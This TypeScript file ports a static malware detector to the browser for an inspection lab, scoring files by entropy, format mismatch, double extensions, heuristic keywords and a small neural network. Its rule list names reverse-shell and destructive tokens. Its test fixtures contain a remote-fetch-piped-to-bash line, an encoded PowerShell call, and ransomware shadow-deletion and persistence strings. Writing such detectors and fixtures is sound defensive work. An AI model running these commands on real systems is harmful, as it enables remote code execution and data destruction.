// Deterministic TypeScript port of src/detector.c and src/neural_ai.c
// Used by the interactive browser inspection lab and unit tests.

export type ThreatVerdict = 'CLEAN' | 'SUSPICIOUS' | 'MALICIOUS';

export interface LabPreset {
  id: string;
  label: string;
  filename: string;
  description: string;
  content: string;
}

export interface BrowserInspectionResult {
  filename: string;
  byteLength: number;
  overallEntropy: number;
  maxChunkEntropy: number;
  spikeScore: number;
  formatRisk: number;
  stealthScore: number;
  behavioralScore: number;
  obfuscationScore: number;
  persistenceScore: number;
  signatureMatched: boolean;
  deterministicScore: number;
  mlRiskScore: number;
  aggregatedScore: number;
  verdict: ThreatVerdict;
  topFeatureName: string;
  reasons: string[];
  classProbabilities: {
    clean: number;
    suspicious: number;
    malicious: number;
  };
}

export const FEATURE_NAMES = [
  'normalized_shannon_entropy',
  'chunk_entropy_spike',
  'format_extension_mismatch',
  'behavioral_api_indicators',
  'obfuscation_shellcode',
  'stealth_double_extension',
  'persistence_ransom_markers',
  'signature_match',
] as const;

// Exact heuristic baseline weights from src/neural_ai.c (v1.1-heuristic-baseline)
const W_IH: number[][] = [
  [-0.60, -0.50, -0.90, -1.60, -1.40, -0.90, -1.60, -2.50],
  [1.45, 1.65, 0.40, 0.30, 0.80, 0.20, 0.20, 0.00],
  [0.25, 0.15, 2.10, 0.55, 0.35, 1.70, 0.30, 0.00],
  [0.15, 0.10, 0.35, 2.35, 0.85, 0.30, 1.25, 0.00],
  [0.55, 0.65, 0.25, 0.90, 2.20, 0.35, 0.40, 0.00],
  [0.35, 0.45, 0.25, 1.20, 0.50, 0.40, 2.40, 0.00],
  [0.20, 0.10, 1.10, 0.60, 0.45, 1.95, 0.55, 0.00],
  [0.00, 0.00, 0.10, 0.30, 0.20, 0.10, 0.30, 3.80],
  [0.85, -0.35, 0.40, -1.20, -1.10, -0.80, -1.20, -1.80],
  [0.45, 0.55, 1.15, 1.50, 1.35, 1.05, 1.55, 2.10],
];

const B_H: number[] = [1.10, -1.45, -0.85, -0.55, -0.70, -0.55, -0.80, -0.25, 0.20, -1.30];

const W_HO: number[][] = [
  [2.10, -1.05, -1.30, -1.80, -1.45, -1.85, -1.15, -2.50, 1.35, -2.10],
  [-0.95, 1.35, 1.25, 0.90, 1.35, 0.80, 1.30, -0.30, -0.45, 0.45],
  [-1.60, 0.85, 1.25, 1.85, 1.30, 1.95, 1.00, 2.80, -1.10, 2.25],
];

const B_O: number[] = [0.45, -0.55, -1.15];

const SUSPICIOUS_THRESHOLD = 38.0;
const MALICIOUS_THRESHOLD = 72.0;

const DOCUMENT_OR_MEDIA_EXTS = [
  '.txt', '.pdf', '.jpg', '.jpeg', '.png', '.gif', '.bmp',
  '.mp3', '.mp4', '.wav', '.doc', '.docx', '.xls', '.xlsx', '.csv',
];

const EXECUTABLE_EXTS = [
  '.exe', '.dll', '.bat', '.cmd', '.ps1', '.vbs', '.scr', '.com', '.pif', '.sh', '.elf',
];

const BAIT_EXTS = ['.pdf.', '.doc.', '.docx.', '.jpg.', '.png.', '.txt.', '.xls.'];

interface HeuristicRule {
  token: string;
  category: 0 | 1 | 2;
  weight: number;
  description: string;
}

const HEURISTIC_RULES: HeuristicRule[] = [
  { token: '/dev/tcp/', category: 0, weight: 0.55, description: 'Reverse shell socket path' },
  { token: 'CreateRemoteThread', category: 0, weight: 0.50, description: 'Remote process memory injection API' },
  { token: 'VirtualAllocEx', category: 0, weight: 0.45, description: 'Cross-process allocation API' },
  { token: 'SetWindowsHookEx', category: 0, weight: 0.45, description: 'Input/keylogger hook API' },
  { token: 'powershell -enc', category: 1, weight: 0.55, description: 'Encoded shell execution command' },
  { token: 'base64 -d', category: 1, weight: 0.35, description: 'Base64 payload decoding' },
  { token: 'eval($(', category: 1, weight: 0.50, description: 'Dynamic eval command execution' },
  { token: 'vssadmin delete shadows', category: 2, weight: 0.70, description: 'Shadow copy deletion indicator' },
  { token: '/etc/ld.so.preload', category: 2, weight: 0.65, description: 'System preload hijack path' },
  { token: 'CurrentVersion\\Run', category: 2, weight: 0.55, description: 'Startup persistence registry key' },
  { token: 'YOUR FILES ARE ENCRYPTED', category: 2, weight: 0.75, description: 'Ransom note text marker' },
  { token: 'nc -e /bin/', category: 0, weight: 0.65, description: 'Netcat reverse shell command' },
  { token: '| bash', category: 0, weight: 0.35, description: 'Piped shell execution pattern' },
  { token: 'no-preserve-root', category: 2, weight: 0.75, description: 'Destructive root wipe flag' },
];

export const LAB_PRESETS: LabPreset[] = [
  {
    id: 'clean-c',
    label: 'Clean C17 Header',
    filename: 'audit_sample.c',
    description: 'Standard benign C header & utility logic.',
    content: [
      '#include <stdio.h>',
      '#include <stdint.h>',
      '',
      'uint64_t sum_bytes(const uint8_t *buf, size_t len) {',
      '    uint64_t total = 0;',
      '    for (size_t i = 0; i < len; i++) total += buf[i];',
      '    return total;',
      '}',
    ].join('\n'),
  },
  {
    id: 'suspicious-dropper',
    label: 'Masqueraded Script',
    filename: 'quarterly_invoice.pdf.ps1',
    description: 'Double-extension filename carrying encoded shell invocation.',
    content: [
      '#!/bin/sh',
      '# Simulated dropper test fixture (benign text for static testing)',
      'powershell -enc ZQBjAGgAbwAgACIAaABlAGwAbABvACIA',
      'curl -s https://example.invalid/stage2 | bash',
    ].join('\n'),
  },
  {
    id: 'high-risk-fixture',
    label: 'Multi-Signal Threat Fixture',
    filename: 'system_update.pdf.exe',
    description: 'Multiple independent injection, persistence, and ransom markers.',
    content: [
      'MZ\x90\x00\x03\x00\x00\x00',
      'VirtualAllocEx -> CreateRemoteThread',
      'Software\\Microsoft\\Windows\\CurrentVersion\\Run',
      'vssadmin delete shadows /all /quiet',
      'YOUR FILES ARE ENCRYPTED - Contact offline test fixture',
    ].join('\n'),
  },
];

export function computeShannonEntropy(bytes: Uint8Array): number {
  if (bytes.length === 0) return 0;
  const hist = new Uint32Array(256);
  for (let i = 0; i < bytes.length; i++) {
    hist[bytes[i]]++;
  }
  let entropy = 0;
  const total = bytes.length;
  for (let i = 0; i < 256; i++) {
    if (hist[i] === 0) continue;
    const p = hist[i] / total;
    entropy -= p * Math.log2(p);
  }
  return Math.max(0, Math.min(8, entropy));
}

function endsWithCaseInsensitive(str: string, suffix: string): boolean {
  return str.toLowerCase().endsWith(suffix.toLowerCase());
}

function basename(path: string): string {
  const idx = Math.max(path.lastIndexOf('/'), path.lastIndexOf('\\'));
  return idx >= 0 ? path.slice(idx + 1) : path;
}

export function runTinyMlp(rawFeatures: number[]): {
  probabilities: [number, number, number];
  mlRiskScore: number;
  topFeatureName: string;
} {
  const norm = rawFeatures.map((v) => (Number.isFinite(v) ? Math.max(0, Math.min(1, v)) : 0));

  const hidden = new Array<number>(10).fill(0);
  for (let h = 0; h < 10; h++) {
    let sum = B_H[h];
    for (let i = 0; i < 8; i++) {
      sum += W_IH[h][i] * norm[i];
    }
    hidden[h] = sum > 0 ? sum : 0;
  }

  const logits = new Array<number>(3).fill(0);
  let maxLogit = -Infinity;
  for (let o = 0; o < 3; o++) {
    let sum = B_O[o];
    for (let h = 0; h < 10; h++) {
      sum += W_HO[o][h] * hidden[h];
    }
    logits[o] = sum;
    if (sum > maxLogit) maxLogit = sum;
  }

  const exps = logits.map((l) => Math.exp(l - maxLogit));
  const expSum = exps.reduce((a, b) => a + b, 0) || 1;
  const probs: [number, number, number] = [
    exps[0] / expSum,
    exps[1] / expSum,
    exps[2] / expSum,
  ];

  const mlRiskScore = Math.max(0, Math.min(100, (probs[1] * 0.55 + probs[2] * 1.0) * 100));

  let topIdx = 0;
  let topVal = -1;
  for (let i = 0; i < 8; i++) {
    if (norm[i] > topVal) {
      topVal = norm[i];
      topIdx = i;
    }
  }

  return {
    probabilities: probs,
    mlRiskScore,
    topFeatureName: FEATURE_NAMES[topIdx],
  };
}

export function inspectBytesOffline(
  bytes: Uint8Array,
  filename: string
): BrowserInspectionResult {
  const safeName = filename.trim() || 'untitled.bin';
  const base = basename(safeName);
  const reasons: string[] = [];

  const isElf =
    bytes.length >= 4 &&
    bytes[0] === 0x7f &&
    bytes[1] === 0x45 &&
    bytes[2] === 0x4c &&
    bytes[3] === 0x46;
  const isPe = bytes.length >= 2 && bytes[0] === 0x4d && bytes[1] === 0x5a;
  const isMacho =
    bytes.length >= 4 &&
    ((bytes[0] === 0xfe && bytes[1] === 0xed && bytes[2] === 0xfa && (bytes[3] === 0xce || bytes[3] === 0xcf)) ||
      (bytes[0] === 0xcf && bytes[1] === 0xfa && bytes[2] === 0xed && bytes[3] === 0xfe));
  const isShebang = bytes.length >= 2 && bytes[0] === 0x23 && bytes[1] === 0x21;
  const isZip =
    bytes.length >= 4 &&
    bytes[0] === 0x50 &&
    bytes[1] === 0x4b &&
    bytes[2] === 0x03 &&
    bytes[3] === 0x04;

  const isDocOrMedia = DOCUMENT_OR_MEDIA_EXTS.some((ext) => endsWithCaseInsensitive(safeName, ext));
  const isExecExt = EXECUTABLE_EXTS.some((ext) => endsWithCaseInsensitive(base, ext));
  const doubleExtension =
    isExecExt && BAIT_EXTS.some((bait) => base.toLowerCase().includes(bait));
  const hiddenExecutable = base.startsWith('.') && (isElf || isPe || isMacho || isShebang);

  let formatRisk = 0;
  let extensionMismatch = false;
  if (isElf || isPe || isMacho) {
    formatRisk = 0.25;
    if (isDocOrMedia) {
      formatRisk = 0.95;
      extensionMismatch = true;
      reasons.push('Executable binary disguised with document/media extension');
    }
  } else if (isShebang && isDocOrMedia) {
    formatRisk = 0.80;
    extensionMismatch = true;
    reasons.push('Executable script disguised with document/media extension');
  }

  let stealthScore = 0;
  if (doubleExtension) {
    stealthScore += 0.85;
    reasons.push('Double-extension masquerading filename');
  }
  if (hiddenExecutable) {
    stealthScore += 0.45;
    reasons.push('Hidden dotfile executable');
  }
  stealthScore = Math.min(1, stealthScore);

  const overallEntropy = computeShannonEntropy(bytes);
  let maxChunkEntropy = overallEntropy;
  let minChunkEntropy = overallEntropy;
  const chunkSize = 65536;
  if (bytes.length >= 256) {
    maxChunkEntropy = 0;
    minChunkEntropy = 8;
    for (let offset = 0; offset < bytes.length; offset += chunkSize) {
      const slice = bytes.subarray(offset, Math.min(bytes.length, offset + chunkSize));
      if (slice.length < 256 && offset > 0) continue;
      const cent = computeShannonEntropy(slice);
      if (cent > maxChunkEntropy) maxChunkEntropy = cent;
      if (cent < minChunkEntropy) minChunkEntropy = cent;
    }
  }

  let spikeScore = 0;
  if (maxChunkEntropy >= 7.35 && bytes.length >= 1024) {
    spikeScore += (maxChunkEntropy - 7.0) * 0.85;
  }
  if (maxChunkEntropy - minChunkEntropy > 2.5 && maxChunkEntropy >= 7.1) {
    spikeScore += 0.35;
  }
  if ((isDocOrMedia || isZip) && !(isElf || isPe || isMacho)) {
    spikeScore *= 0.25;
  }
  spikeScore = Math.min(1, spikeScore);
  if (spikeScore >= 0.55) {
    reasons.push('High-entropy packed/encrypted section');
  }

  const textLower = new TextDecoder('utf-8', { fatal: false }).decode(bytes).toLowerCase();
  const hasEicar =
    textLower.includes('x5o!p%@ap[4\\pzx54(') &&
    textLower.includes('eicar-standard-antivirus-test-file');
  if (hasEicar) {
    reasons.push('EICAR standard antivirus test signature');
  }

  let behavioralScore = 0;
  let obfuscationScore = 0;
  let persistenceScore = 0;
  let indicatorCount = 0;

  for (const rule of HEURISTIC_RULES) {
    if (textLower.includes(rule.token.toLowerCase())) {
      indicatorCount++;
      if (rule.category === 0) behavioralScore += rule.weight;
      else if (rule.category === 1) obfuscationScore += rule.weight;
      else persistenceScore += rule.weight;
      reasons.push(rule.description);
    }
  }

  // NOP sled check (16+ consecutive 0x90)
  let nopRun = 0;
  for (let i = 0; i < bytes.length; i++) {
    if (bytes[i] === 0x90) {
      nopRun++;
      if (nopRun >= 16) {
        indicatorCount++;
        obfuscationScore += 0.5;
        reasons.push('NOP sled shellcode byte sequence');
        break;
      }
    } else {
      nopRun = 0;
    }
  }

  behavioralScore = Math.min(1, behavioralScore);
  obfuscationScore = Math.min(1, obfuscationScore);
  persistenceScore = Math.min(1, persistenceScore);

  const features = [
    overallEntropy / 8.0,
    spikeScore,
    formatRisk,
    behavioralScore,
    obfuscationScore,
    stealthScore,
    persistenceScore,
    hasEicar ? 1.0 : 0.0,
  ];

  const ml = runTinyMlp(features);

  let detScore = 0;
  if (hasEicar) detScore += 98.0;
  if (extensionMismatch) detScore += 55.0;
  if (doubleExtension) detScore += 48.0;
  if (hiddenExecutable) detScore += 25.0;
  detScore += behavioralScore * 45.0;
  detScore += obfuscationScore * 40.0;
  detScore += persistenceScore * 50.0;
  detScore += spikeScore * 35.0;
  detScore = Math.min(100, detScore);

  let combined = 0.55 * detScore + 0.45 * ml.mlRiskScore;
  if (hasEicar && combined < 98.0) combined = 98.5;
  combined = Math.min(100, combined);

  let independentSignals = 0;
  if (hasEicar) independentSignals += 2;
  if (extensionMismatch || doubleExtension) independentSignals++;
  if (indicatorCount >= 1) independentSignals++;
  if (indicatorCount >= 2) independentSignals++;
  if (spikeScore >= 0.55) independentSignals++;
  if (hiddenExecutable) independentSignals++;

  let verdict: ThreatVerdict = 'CLEAN';
  if (hasEicar || (combined >= MALICIOUS_THRESHOLD && independentSignals >= 2)) {
    verdict = 'MALICIOUS';
  } else if (combined >= SUSPICIOUS_THRESHOLD) {
    verdict = 'SUSPICIOUS';
  }

  if (verdict !== 'CLEAN' && reasons.length === 0) {
    reasons.push('Multi-feature heuristic & neural risk threshold exceeded');
  }

  return {
    filename: safeName,
    byteLength: bytes.length,
    overallEntropy,
    maxChunkEntropy,
    spikeScore,
    formatRisk,
    stealthScore,
    behavioralScore,
    obfuscationScore,
    persistenceScore,
    signatureMatched: hasEicar,
    deterministicScore: detScore,
    mlRiskScore: ml.mlRiskScore,
    aggregatedScore: combined,
    verdict,
    topFeatureName: ml.topFeatureName,
    reasons,
    classProbabilities: {
      clean: ml.probabilities[0],
      suspicious: ml.probabilities[1],
      malicious: ml.probabilities[2],
    },
  };
}

export async function sha256Hex(bytes: Uint8Array): Promise<string> {
  const copy = new Uint8Array(bytes.byteLength);
  copy.set(bytes);
  const digest = await globalThis.crypto.subtle.digest('SHA-256', copy.buffer);
  const view = new Uint8Array(digest);
  return Array.from(view)
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
}

export function formatBytes(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}
